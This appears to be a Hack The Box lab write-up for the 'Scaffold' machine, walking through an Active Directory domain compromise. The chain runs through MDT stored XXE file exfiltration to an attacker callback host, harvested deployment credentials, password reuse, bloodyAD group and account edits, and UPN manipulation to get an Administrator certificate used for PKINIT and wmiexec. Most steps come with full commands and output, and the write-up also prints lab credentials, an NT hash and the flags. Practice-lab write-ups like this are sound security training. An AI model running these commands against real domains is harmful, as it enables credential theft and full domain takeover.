# Hack The Box: Scaffold

## Overview

**Difficulty:** Hard  
**Target:** `10.129.246.248`  
**Domain:** `scaffold.htb`  
**Domain controller:** `DC`  
**Starting credentials:** `j.harris / Harr1sHelpdesk2026!Breach`

Scaffold is an Active Directory machine built around several small weaknesses that become powerful when chained together:

1. Unauthenticated Microsoft Deployment Toolkit (MDT) monitoring services.
2. Stored out-of-band XXE in the MDT monitoring API.
3. Deployment credentials exposed in MDT configuration files.
4. Password reuse and delegated Active Directory permissions.
5. Security-enabled versus distribution-group manipulation.
6. Weak certificate mapping through a writable `userPrincipalName`.
7. PKINIT authentication as Administrator.

The final objective was to retrieve the dynamic user and root flags from the live instance.

## Flags

- **User:** `cef72edc5df0362b897b7f2f4b5ab508`
- **Root:** `bde6830edcd68d17b1f82b40684edc92`

## 1. Enumeration

A full TCP scan showed a Windows domain controller with IIS, WinRM, and the MDT monitoring service exposed:

```bash
nmap -Pn -p- --min-rate 3000 -T4 10.129.246.248
```

Important ports:

```text
53/tcp     DNS
80/tcp     HTTP
88/tcp     Kerberos
135/tcp    MSRPC
389/tcp    LDAP
443/tcp    HTTPS
445/tcp    SMB
636/tcp    LDAPS
3268/tcp   Global Catalog LDAP
3269/tcp   Global Catalog LDAPS
5985/tcp   WinRM
9389/tcp   ADWS
9800/tcp   MDT event service
9801/tcp   MDT data service
```

The MDT endpoints were accessible without authentication:

```bash
curl http://10.129.246.248:9801/MDTMonitorData/
```

The service exposed these OData collections:

```text
Computers
ComputerIdentities
NextIDs
```

The starting credentials were valid over SMB:

```bash
smbclient.py 'j.harris:Harr1sHelpdesk2026!Breach@10.129.246.248'
```

Available shares included `DeploymentShare$`, `REMINST`, `SYSVOL`, `NETLOGON`, and the standard administrative shares.

## 2. MDT Stored XXE

MDT's event service on port `9800` supports `PostEvent` and `GetSettings`. The data service on port `9801` allows unauthenticated modification of computer records.

An attacker can:

1. Create a computer record through `PostEvent`.
2. Store an external-DTD XML payload in its `Settings` property.
3. Call `GetSettings` to make the server parse the payload.
4. Exfiltrate a local file through an external HTTP callback.

I used `wtftp` to automate the attack:

```bash
git clone https://github.com/garrettfoster13/wtftp.git
python3 -m venv .venv
.venv/bin/pip install certipy-ad python-registry requests scapy tftpy
cd wtftp
```

The important detail was that the deployment share was located on the `Y:` drive. The default `C:` path used by the tool did not exist on this target.

### Bootstrap.ini

```bash
../.venv/bin/python -u wtftp.py exfil \
  -t 10.129.246.248 \
  -d 10.10.17.145 \
  -s Y:/DeploymentShare/Control \
  -f Bootstrap.ini
```

This returned:

```ini
[Settings]
Priority=Default

[Default]
DeployRoot=\\DC\DeploymentShare$
UserID=svc_mdt
UserPassword=RubiksCubeTwice2026!
UserDomain=scaffold.htb
SkipBDDWelcome=YES
```

### CustomSettings.ini

```bash
../.venv/bin/python -u wtftp.py exfil \
  -t 10.129.246.248 \
  -d 10.10.17.145 \
  -s Y:/DeploymentShare/Control \
  -f CustomSettings.ini
```

The relevant credentials were:

```ini
UserID=svc_deploy
UserPassword=DeployPipe2026$Secure
UserDomain=scaffold.htb

JoinDomain=scaffold.htb
DomainAdmin=svc_deploy
DomainAdminPassword=Depl0yPipe2026$Secure
```

The two passwords are intentionally similar. The useful domain credential contained a zero in `Depl0y`:

```text
svc_deploy / Depl0yPipe2026$Secure
```

Testing password reuse revealed that the same password also belonged to `r.wilson`:

```text
r.wilson / Depl0yPipe2026$Secure
```

The `svc_mdt` account was expired, while `svc_deploy` and `r.wilson` authenticated successfully.

## 3. Active Directory Delegation

### Writable group types

Enumerating writable objects as `svc_deploy`:

```bash
bloodyAD \
  -H 10.129.246.248 \
  -d scaffold.htb \
  -u svc_deploy \
  -p 'Depl0yPipe2026$Secure' \
  get writable --detail
```

 showed write access to `groupType` on:

```text
CN=IT,OU=IT,OU=Scaffold,DC=scaffold,DC=htb
CN=Quarantined_Accounts,OU=Scaffold,DC=scaffold,DC=htb
```

Their initial states were:

```text
IT                     groupType = 2            (distribution group)
Quarantined_Accounts   groupType = -2147483640 (security-enabled universal group)
```

`m.carter` belonged to both groups. The account was disabled:

```text
userAccountControl = 66050
primaryGroupID     = 513
```

Its description disclosed a temporary password:

```text
Retained for endpoint migration validation. Temp reset: BlueSkyTempReset2026!
```

The intended token state required `IT` to become security-enabled and `Quarantined_Accounts` to become a distribution group:

```bash
bloodyAD -H 10.129.246.248 -d scaffold.htb \
  -u svc_deploy -p 'Depl0yPipe2026$Secure' \
  set object IT groupType -v=-2147483646 --raw --bak

bloodyAD -H 10.129.246.248 -d scaffold.htb \
  -u svc_deploy -p 'Depl0yPipe2026$Secure' \
  set object Quarantined_Accounts groupType -v=8 --raw --bak
```

### Helpdesk operator self-membership

The security descriptor on `Helpdesk operator` gave `r.wilson` validated write access to the group's `Member` property. This permitted `r.wilson` to add **itself**, not an arbitrary user. Attempting to add `j.harris` returned insufficient access rights.

Adding `r.wilson` to the group worked:

```bash
bloodyAD -H 10.129.246.248 -d scaffold.htb \
  -u r.wilson -p 'Depl0yPipe2026$Secure' \
  add groupMember 'Helpdesk operator' r.wilson
```

The `Helpdesk operator` group had `GENERIC_WRITE` over `m.carter`. `r.wilson` could therefore enable the account:

```bash
bloodyAD -H 10.129.246.248 -d scaffold.htb \
  -u r.wilson -p 'Depl0yPipe2026$Secure' \
  set object m.carter userAccountControl -v=66048 --raw --bak
```

The resulting state was:

```text
userAccountControl = 66048
primaryGroupID     = 513
```

`m.carter / BlueSkyTempReset2026!` then authenticated successfully over SMB.

The referenced attack path can continue through MMC20 DCOM execution. In this run, DCOM activation returned `E_ACCESSDENIED`, but this did not block the final escalation: `r.wilson` already possessed the delegated write access needed for the certificate attack.

## 4. Administrator Certificate Through UPN Manipulation

Because `r.wilson` had generic write access to `m.carter`, it could modify `userPrincipalName`.

The normal `User` certificate template:

- Was enabled.
- Allowed enrollment by domain users.
- Supported client authentication.
- Built the certificate identity from Active Directory.
- Did not require the enrollee to supply an arbitrary SAN directly.

The domain controller's weak certificate-mapping behavior allowed a certificate containing `UPN=Administrator` and no SID extension to authenticate as Administrator.

### Temporarily modify m.carter

```bash
bloodyAD -H 10.129.246.248 -d scaffold.htb \
  -u r.wilson -p 'Depl0yPipe2026$Secure' \
  set object m.carter userPrincipalName -v Administrator --bak

bloodyAD -H 10.129.246.248 -d scaffold.htb \
  -u r.wilson -p 'Depl0yPipe2026$Secure' \
  set object m.carter mail -v 'm.carter@scaffold.htb' --bak
```

The temporary `mail` value satisfied the template's subject requirements.

### Request the certificate

```bash
.venv/bin/certipy req \
  -u 'm.carter@scaffold.htb' \
  -p 'BlueSkyTempReset2026!' \
  -dc-ip 10.129.246.248 \
  -target 10.129.246.248 \
  -ca 'scaffold-DC-CA' \
  -template 'User'
```

The request succeeded:

```text
[*] Request ID is 43
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator'
[*] Certificate has no object SID
[*] Saving certificate and private key to 'administrator.pfx'
```

The certificate had:

```text
Subject: CN=m.carter, OU=Users, OU=Scaffold, DC=scaffold, DC=htb
Issuer:  scaffold-DC-CA
SAN:     UPN=Administrator
SID:     none
```

### Restore m.carter immediately

```bash
bloodyAD -H 10.129.246.248 -d scaffold.htb \
  -u r.wilson -p 'Depl0yPipe2026$Secure' \
  set object m.carter userPrincipalName -v 'm.carter@scaffold.htb'

bloodyAD -H 10.129.246.248 -d scaffold.htb \
  -u r.wilson -p 'Depl0yPipe2026$Secure' \
  set object m.carter mail
```

The issued certificate remained valid after the directory object was restored.

## 5. PKINIT and Clock Synchronization

Initial authentication failed because the attacking machine and DC were approximately seven hours apart:

```bash
.venv/bin/certipy auth \
  -pfx administrator.pfx \
  -username Administrator \
  -domain scaffold.htb \
  -dc-ip 10.129.246.248
```

Result:

```text
KRB_AP_ERR_SKEW: Clock skew too great
```

A useful troubleshooting detail was that simply setting the clock was not enough: the active NTP service immediately reset it between creation of the Kerberos request and its encrypted timestamp. NTP had to be disabled temporarily.

The standard approach is:

```bash
sudo timedatectl set-ntp false
sudo ntpdate -u 10.129.246.248

.venv/bin/certipy auth \
  -pfx administrator.pfx \
  -username Administrator \
  -domain scaffold.htb \
  -dc-ip 10.129.246.248

sudo timedatectl set-ntp true
```

For the live run, I temporarily aligned the clock programmatically, performed the authentication, and restored the original clock and NTP state immediately afterward.

Successful authentication returned an Administrator TGT and NT hash:

```text
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@scaffold.htb':
    aad3b435b51404eeaad3b435b51404ee:cb9ec119e1de7e83330a91c04fed3979
```

## 6. Reading the Flags

With the Administrator NT hash, WMI provided remote execution:

```bash
wmiexec.py \
  -hashes 'aad3b435b51404eeaad3b435b51404ee:cb9ec119e1de7e83330a91c04fed3979' \
  'scaffold.htb/Administrator@10.129.246.248' \
  'type C:\Users\m.carter\Desktop\user.txt'
```

User flag:

```text
cef72edc5df0362b897b7f2f4b5ab508
```

Root flag:

```bash
wmiexec.py \
  -hashes 'aad3b435b51404eeaad3b435b51404ee:cb9ec119e1de7e83330a91c04fed3979' \
  'scaffold.htb/Administrator@10.129.246.248' \
  'type C:\Users\Administrator\Desktop\root.txt'
```

```text
bde6830edcd68d17b1f82b40684edc92
```

## 7. Cleanup

The temporary directory changes were restored after retrieving the flags.

First, `m.carter` was returned to its original disabled state:

```bash
bloodyAD -H 10.129.246.248 -d scaffold.htb \
  -u r.wilson -p 'Depl0yPipe2026$Secure' \
  set object m.carter userAccountControl -v=66050 --raw
```

`r.wilson` was removed from `Helpdesk operator`:

```bash
bloodyAD -H 10.129.246.248 -d scaffold.htb \
  -u r.wilson -p 'Depl0yPipe2026$Secure' \
  remove groupMember 'Helpdesk operator' r.wilson
```

The original group types were restored:

```bash
bloodyAD -H 10.129.246.248 -d scaffold.htb \
  -u svc_deploy -p 'Depl0yPipe2026$Secure' \
  set object IT groupType -v=2 --raw

bloodyAD -H 10.129.246.248 -d scaffold.htb \
  -u svc_deploy -p 'Depl0yPipe2026$Secure' \
  set object Quarantined_Accounts groupType -v=-2147483640 --raw
```

The MDT computer records created during XXE testing were deleted through the OData API. Local certificate files, credential caches, callback listeners, and temporary tooling were also removed.

Final verification confirmed:

```text
m.carter.userPrincipalName = m.carter@scaffold.htb
m.carter.mail              = absent
m.carter.userAccountControl = 66050
Helpdesk operator members  = none
IT.groupType               = 2
Quarantined_Accounts.groupType = -2147483640
MDT Computers collection   = empty
NTP service                = active
```

## Conclusion

The decisive relationship was:

```text
r.wilson can add itself to Helpdesk operator
                  +
Helpdesk operator can modify m.carter
                  +
m.carter can enroll for a User certificate
                  +
The KDC accepts weak UPN certificate mapping
                  =
Administrator authentication
```

Scaffold demonstrates why Active Directory security cannot be assessed only by looking for obvious administrator credentials. A writable UPN, a seemingly routine certificate template, password reuse, and an old certificate-mapping implementation were enough to turn delegated helpdesk access into full domain compromise.
